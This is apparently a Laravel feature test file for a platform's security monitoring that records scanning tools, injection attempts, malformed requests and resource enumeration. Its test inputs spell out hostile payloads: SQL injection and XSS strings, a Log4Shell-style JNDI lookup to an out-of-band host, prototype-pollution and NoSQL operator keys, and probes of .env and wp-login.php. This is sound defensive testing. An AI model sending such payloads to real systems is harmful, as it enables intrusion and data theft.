<?php

/**
 * @file SecurityProbingTest.php
 * @path api/tests/Feature/Core/SecurityProbingTest.php
 * @project JS web-platform
 * @author JS
 * @created 2026
 * @description Feature tests of "who tries what" (issue #84, patch 1): RequestInspector through the
 *   middleware DetectProbing of the `api` group, the exception handlers (resource enumeration, a
 *   body over the limit) and the probe fallback of routes/seo.php - which requests become which
 *   security events, that only names (never values) are stored and that ordinary requests stay
 *   unrecorded.
 * @dependencies
 * - Tests\TestCase (SQLite in-memory schema, account helpers).
 */

namespace Tests\Feature\Core;

use App\Models\Core\CoreSecurityEvent;
use App\Models\Core\CoreSecurityEventHit;
use App\Services\Security\RequestInspector;
use Illuminate\Http\Exceptions\PostTooLargeException;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Route;
use Symfony\Component\HttpKernel\Exception\AccessDeniedHttpException;
use Tests\TestCase;

/**
 * @description RequestInspector, DetectProbing, the probe fallback and the enumeration counter.
 */
class SecurityProbingTest extends TestCase
{
    /**
     * @description Everything stored by the security monitoring except the sample of the request
     *   (sysadmin only, patch 3), as one string - to prove a value of the request is nowhere else.
     * @return string
     */
    private function storedText(): string
    {
        $events = DB::table('core_security_events')->get()->map(fn ($row) => array_diff_key((array) $row, ['payload_sample' => true]));

        return json_encode([$events, DB::table('core_security_event_hits')->get()]);
    }

    /**
     * @description The note of the only event of a type.
     * @param string $type Event type.
     * @return string|null
     */
    private function note(string $type): ?string
    {
        return CoreSecurityEvent::where('event_type', $type)->sole()->context_data['note'] ?? null;
    }

    /**
     * @description A known scanning tool in the User-Agent is `tool_signature` with the tool name;
     *   its paths are the hits of one event.
     * @input GET /api/version twice and /api/x with the User-Agent "sqlmap/1.8".
     * @output One tool_signature (warning), note 'tool: sqlmap', occurrences 3, hits api/version
     *   (2×) and api/x.
     */
    public function test_scanning_tool_is_recorded(): void
    {
        $headers = ['User-Agent' => 'sqlmap/1.8#stable (https://sqlmap.org)'];
        $this->getJson('/api/version', $headers);
        $this->getJson('/api/version', $headers);
        $this->getJson('/api/x', $headers);

        $event = CoreSecurityEvent::where('event_type', 'tool_signature')->sole();
        $this->assertSame('warning', $event->severity);
        $this->assertSame('tool: sqlmap', $event->context_data['note']);
        $this->assertSame(3, $event->occurrences);
        $this->assertSame(['api/version' => 2, 'api/x' => 1], $event->hits()->orderBy('id')->pluck('hits', 'path')->all());
    }

    /**
     * @description Attack patterns in the query, the path and the headers are `injection_attempt`
     *   with the names of the patterns and fields - the values are stored nowhere.
     * @input GET /api/version?id=1' UNION SELECT password FROM users--&q=<script>alert(1)</script>
     *   with the header X-Forwarded-For ${jndi:ldap://x.oastify.com/a}.
     * @output Note 'sqli: query.id; xss: query.q; jndi: header.x-forwarded-for; oast:
     *   header.x-forwarded-for'; nothing stored but the sample of the request (sysadmin only)
     *   contains UNION, script>, ldap:, oastify.com - the sample does contain UNION.
     */
    public function test_injection_in_query_and_headers(): void
    {
        $this->getJson('/api/version?' . http_build_query(['id' => "1' UNION SELECT password FROM users--", 'q' => '<script>alert(1)</script>']), [
            'X-Forwarded-For' => '${jndi:ldap://x.oastify.com/a}',
        ])->assertOk();

        $this->assertSame('sqli: query.id; xss: query.q; jndi: header.x-forwarded-for; oast: header.x-forwarded-for', $this->note('injection_attempt'));
        $stored = $this->storedText();
        foreach (['UNION', 'script>', 'ldap:', 'oastify.com', 'password FROM'] as $value) {
            $this->assertStringNotContainsStringIgnoringCase($value, $stored);
        }
        $this->assertStringContainsString('UNION SELECT', (string) DB::table('core_security_events')->value('payload_sample'));
    }

    /**
     * @description The body of a public request is looked at; the keys of passwords and tokens are
     *   skipped, attack keys (prototype pollution, NoSQL operators) are found by their name.
     * @input POST /api/login {email: "a@b.cz\"><svg onload=alert(1)>", password: "<script>",
     *   __proto__: {x: 1}, filter: {$ne: null}} (form body).
     * @output Note with 'xss: body.email', 'proto: body.__proto__', 'nosql: body.filter.$ne' and
     *   without body.password.
     */
    public function test_injection_in_public_body(): void
    {
        $this->postJson('/api/login', [
            'email' => 'a@b.cz"><svg onload=alert(1)>', 'password' => '<script>',
            '__proto__' => ['x' => 1], 'filter' => ['$ne' => null],
        ]);

        $note = $this->note('injection_attempt');
        $this->assertStringContainsString('xss: body.email', $note);
        $this->assertStringContainsString('proto: body.__proto__', $note);
        $this->assertStringContainsString('nosql: body.filter.$ne', $note);
        $this->assertStringNotContainsString('password', $note);
    }

    /**
     * @description The body of a signed-in admin (a real token) is content (pages, templates) and
     *   is not looked at; its query still is.
     * @input With a token: PUT /api/core/security_events/1 with a note "<script>x</script>"; then
     *   GET /api/core/security_events?search=<script>.
     * @output No injection_attempt after the PUT; one after the GET with 'xss: query.search'.
     */
    public function test_admin_body_is_not_scanned_but_query_is(): void
    {
        $headers = $this->bearer($this->userWith(['core-security-view', 'core-security-update']));
        $this->putJson('/api/core/security_events/1', ['notes' => '<script>x</script>'], $headers);
        $this->assertFalse(CoreSecurityEvent::where('event_type', 'injection_attempt')->exists());

        $this->getJson('/api/core/security_events?search=' . urlencode('<script>'), $headers);
        $this->assertSame('xss: query.search', $this->note('injection_attempt'));
    }

    /**
     * @description Ordinary texts of real visitors match no pattern.
     * @input POST /api/login with texts: "O'Brien and 1 = 1 apple", "select the product from the
     *   list", "a & b | c", "../images/a.png", "{{ name }}", "Price: $ 5", a long e-mail.
     * @output No injection_attempt.
     */
    public function test_ordinary_texts_are_not_attacks(): void
    {
        foreach (["O'Brien and 1 = 1 apple", 'select the product from the list', 'a & b | c', '../images/a.png', '{{ name }}', 'Price: $ 5', 'jan.novak+shop@example.com'] as $text) {
            $this->postJson('/api/login', ['email' => $text, 'password' => 'x']);
            $this->getJson('/api/version?q=' . urlencode($text));
        }

        $this->assertFalse(CoreSecurityEvent::where('event_type', 'injection_attempt')->exists());
    }

    /**
     * @description Malformed requests: unreadable JSON, a body type the API never takes, invalid
     *   UTF-8 in the address. A valid JSON body is no event.
     * @input POST /api/login with '{"email":' as JSON; with '<x/>' as application/xml; GET
     *   /api/version?q=%FF; POST /api/login with valid JSON.
     * @output One malformed_request event with the hits 'invalid_json', 'content_type:
     *   application/xml' and 'invalid_utf8'.
     */
    public function test_malformed_requests(): void
    {
        $this->call('POST', '/api/login', [], [], [], ['CONTENT_TYPE' => 'application/json', 'HTTP_ACCEPT' => 'application/json'], '{"email":');
        $this->call('POST', '/api/login', [], [], [], ['CONTENT_TYPE' => 'application/xml', 'HTTP_ACCEPT' => 'application/json'], '<x/>');
        $this->get('/api/version?q=%FF');
        $this->postJson('/api/login', ['email' => 'a@b.cz', 'password' => 'x']);

        $event = CoreSecurityEvent::where('event_type', 'malformed_request')->sole();
        $this->assertEqualsCanonicalizing(['invalid_json', 'content_type: application/xml', 'invalid_utf8'], $event->hits()->pluck('note')->all());
    }

    /**
     * @description A body over the size limit is recorded (its content is never read); the
     *   standard 413 answer stays.
     * @input A test route throwing PostTooLargeException.
     * @output 413, malformed_request with the note 'too_large'.
     */
    public function test_too_large_body(): void
    {
        Route::middleware('api')->post('/api/_test/too-large', fn () => throw new PostTooLargeException());

        $this->postJson('/api/_test/too-large')->assertStatus(413);
        $this->assertSame('too_large', $this->note('malformed_request'));
    }

    /**
     * @description Trying other people's records: from the 10th "not found" answer of one actor
     *   within 5 minutes it is `resource_enumeration`; fewer is nothing (a deleted record happens).
     * @input An account with the view permission: GET /api/core/security_events/{1..9}, then 10 and
     *   11 (none exists).
     * @output After 9 requests no event; after 11 one resource_enumeration with occurrences 2,
     *   hits api/core/security_events/10 and /11 with the note 'not_found'; the answers stay 404.
     */
    public function test_resource_enumeration(): void
    {
        $this->signIn($this->userWith(['core-security-view']));
        for ($id = 1; $id <= 9; $id++) {
            $this->getJson("/api/core/security_events/{$id}")->assertNotFound();
        }
        $this->assertFalse(CoreSecurityEvent::where('event_type', 'resource_enumeration')->exists());

        $this->getJson('/api/core/security_events/10')->assertNotFound();
        $this->getJson('/api/core/security_events/11')->assertNotFound();

        $event = CoreSecurityEvent::where('event_type', 'resource_enumeration')->sole();
        $this->assertSame(2, $event->occurrences);
        $this->assertSame(['api/core/security_events/10', 'api/core/security_events/11'], $event->hits()->orderBy('id')->pluck('path')->all());
        $this->assertSame(['not_found'], $event->hits()->distinct()->pluck('note')->all());
    }

    /**
     * @description A refused record (a policy - AccessDeniedHttpException) counts the same way;
     *   a missing route (the API fallback) does not count (it is a scan_probe).
     * @input 10 × GET of a test route throwing AccessDeniedHttpException; 15 × GET /api/nothing-here.
     * @output One resource_enumeration with the note 'forbidden'; scan_probe recorded, no second
     *   enumeration event.
     */
    public function test_forbidden_counts_and_unknown_paths_do_not(): void
    {
        Route::middleware('api')->get('/api/_test/deny', fn () => throw new AccessDeniedHttpException());
        for ($i = 0; $i < 10; $i++) {
            $this->getJson('/api/_test/deny')->assertForbidden();
        }
        for ($i = 0; $i < 15; $i++) {
            $this->getJson('/api/nothing-here');
        }

        $this->assertSame('forbidden', CoreSecurityEvent::where('event_type', 'resource_enumeration')->sole()->hits()->value('note'));
        $this->assertSecurityEvent('scan_probe');
    }

    /**
     * @description The probe fallback outside /api: a path of a probe (any method) is recorded as
     *   scan_probe with its hits and answered with a plain 404; a tool is recognised there too.
     *   /api keeps its own fallback.
     * @input GET /wp-login.php, POST /.env with the User-Agent "Nuclei", GET and POST /api/nothing.
     * @output 404 text 'Not Found.' (no JSON); POST /api/nothing 405 as before; one scan_probe
     *   with the hits wp-login.php (GET), .env (POST) and api/nothing; tool_signature 'tool: nuclei'.
     */
    public function test_probe_fallback_outside_api(): void
    {
        $this->get('/wp-login.php')->assertNotFound()->assertSeeText('Not Found.')->assertHeader('Content-Type', 'text/plain; charset=UTF-8');
        $this->post('/.env', [], ['User-Agent' => 'Nuclei - Open-source project'])->assertNotFound();
        $this->getJson('/api/nothing')->assertNotFound()->assertJson(['message' => 'Not Found.']);
        // /api is never answered by the probe fallback (POST there stays the 405 of the API fallback)
        $this->postJson('/api/nothing')->assertStatus(405);

        $probe = CoreSecurityEvent::where('event_type', 'scan_probe')->sole();
        $this->assertEqualsCanonicalizing([['GET', 'wp-login.php'], ['POST', '.env'], ['GET', 'api/nothing']],
            $probe->hits()->get()->map(fn ($hit) => [$hit->method, $hit->path])->all());
        $this->assertSame('tool: nuclei', $this->note('tool_signature'));
    }

    /**
     * @description The internal door of the proxy (127.0.0.1:8080 - the smoke test of a release)
     *   gets the same answer of the probe fallback, but is never recorded; the public address is.
     * @input GET http://127.0.0.1:8080/wp-login.php with the User-Agent "sqlmap"; GET
     *   http://example.com/wp-login.php.
     * @output Both 404 'Not Found.'; one scan_probe (of example.com), no tool_signature.
     */
    public function test_internal_door_is_not_recorded(): void
    {
        $this->get('http://127.0.0.1:8080/wp-login.php', ['User-Agent' => 'sqlmap/1.8'])->assertNotFound()->assertSeeText('Not Found.');
        $this->assertSame(0, CoreSecurityEvent::count());

        $this->get('http://example.com/wp-login.php')->assertNotFound()->assertSeeText('Not Found.');
        $this->assertSame(['scan_probe'], CoreSecurityEvent::pluck('event_type')->all());
    }

    /**
     * @description An ordinary request of the application is no event and has no hit.
     * @input GET /api/version with a browser User-Agent; POST /api/login with valid JSON.
     * @output No tool_signature / injection_attempt / malformed_request; no hit except of the
     *   login_failed event.
     */
    public function test_ordinary_requests_are_not_recorded(): void
    {
        $browser = ['User-Agent' => 'Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0'];
        $this->getJson('/api/version', $browser)->assertOk();
        $this->postJson('/api/login', ['email' => 'nobody@example.com', 'password' => 'wrong'], $browser);

        $this->assertSame(0, CoreSecurityEvent::whereIn('event_type', ['tool_signature', 'injection_attempt', 'malformed_request', 'resource_enumeration'])->count());
        $this->assertSame(0, CoreSecurityEventHit::whereHas('event', fn ($q) => $q->where('event_type', '!=', 'login_failed'))->count());
    }

    /**
     * @description The inspector never breaks a request: a failure of the database is only
     *   reported.
     * @input The security events table dropped; GET /api/version with the User-Agent "sqlmap".
     * @output 200.
     */
    public function test_inspector_never_breaks_the_request(): void
    {
        \Illuminate\Support\Facades\Schema::drop('core_security_event_hits');
        \Illuminate\Support\Facades\Schema::drop('core_security_events');

        $this->getJson('/api/version', ['User-Agent' => 'sqlmap/1.8'])->assertOk();
        RequestInspector::countMiss(request(), 'not_found');
        $this->assertTrue(true);
    }
}
